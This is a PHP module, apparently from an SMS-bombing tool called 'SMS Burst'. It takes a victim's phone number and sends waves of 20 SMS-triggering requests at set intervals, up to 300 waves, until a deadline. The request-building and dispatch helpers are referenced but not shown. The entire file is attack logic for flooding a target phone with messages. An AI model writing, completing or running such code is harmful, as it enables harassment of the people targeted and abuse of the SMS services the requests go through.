<?php
// sms.php — SMS Burst. extra1=interval_ms, extra2=duration_ms

declare(strict_types=1);

function mod_sms_run(string $target, string $intervalRaw, string $durationRaw, string $mode): array {
    $phone      = cfg_normalize_phone($target);
    $intervalMs = max(0, (int)($intervalRaw !== '' ? $intervalRaw : 200));
    $durationMs = max(1000, (int)($durationRaw !== '' ? $durationRaw : 10000));
    $deadline   = microtime(true) + ($durationMs / 1000.0);

    $waveSize  = 20;
    $maxWaves  = 300;
    $all       = [];
    $waveIndex = 0;

    while (microtime(true) < $deadline && $waveIndex < $maxWaves) {
        $reqs = build_sms_requests($phone, $waveSize);
        $all  = array_merge($all, dispatch_batch($reqs));
        $waveIndex++;

        if ($intervalMs > 0) {
            $remain = $deadline - microtime(true);
            if ($remain <= 0) break;
            $sleep = min($intervalMs, (int)($remain * 1000));
            if ($sleep > 0) usleep($sleep * 1000);
        }
    }

    if (!$all) {
        return [[
            'ok' => false, 'name' => 'sms_dispatcher', 'event' => 'sms_send',
            'code' => 0, 'msg' => 'no requests executed',
        ]];
    }
    return $all;
}